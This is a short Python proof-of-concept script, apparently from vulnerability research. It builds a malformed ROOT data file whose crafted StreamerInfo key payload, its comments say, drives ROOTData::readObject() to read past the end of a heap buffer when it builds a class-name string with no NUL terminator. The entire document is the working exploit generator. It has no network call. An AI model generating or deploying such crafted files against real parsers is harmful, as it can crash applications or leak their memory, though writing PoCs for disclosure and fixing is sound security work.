#!/usr/bin/env python3
# Variant 2: reaches ROOTData::readObject() with tag 0xFFFFFFFF at the end of the
# key payload and no NUL terminator -> std::string clname = buf runs strlen past the heap buffer.
import struct, sys

def be(fmt, *v): return struct.pack(">" + fmt, *v)

payload = bytearray()
payload += be("I", 0x4000000E) + be("h", 1)   # Version()
payload += be("I", 2) + b"\x00" * 6           # SkipObject()
payload += bytes([0])                          # String() -> empty TString
payload += be("i", 1)                          # nobj = 1
payload += be("I", 0x40000001)                 # readObject: tag with 0x40000000
payload += be("I", 0xFFFFFFFF)                 # readObject: new class name follows
assert len(payload) == 29

cname, name, title = b"TList", b"StreamerInfo", b""
lkey = 26 + (1 + len(cname)) + (1 + len(name)) + (1 + len(title))
key = bytearray()
key += be("i", lkey + len(payload))
key += be("h", 1000)
key += be("I", len(payload))
key += b"\x00" * 4
key += be("H", lkey)
key += be("h", 1)
key += b"\x00" * 4
key += be("i", 0)
key += bytes([len(cname)]) + cname
key += bytes([len(name)]) + name
key += bytes([len(title)]) + title
assert len(key) == lkey

size = 64 + len(key) + len(payload)
out = bytearray(b"\x00" * 64)
out[0:4] = b"root"
out[4:8] = be("i", 1000000)
out[8:12] = be("i", 64)
out[12:20] = be("q", size)
out[33:37] = be("i", 0)
out += key + payload
open(sys.argv[1] if len(sys.argv) > 1 else "poc_oob2.root", "wb").write(out)
print("wrote", len(out), "bytes")
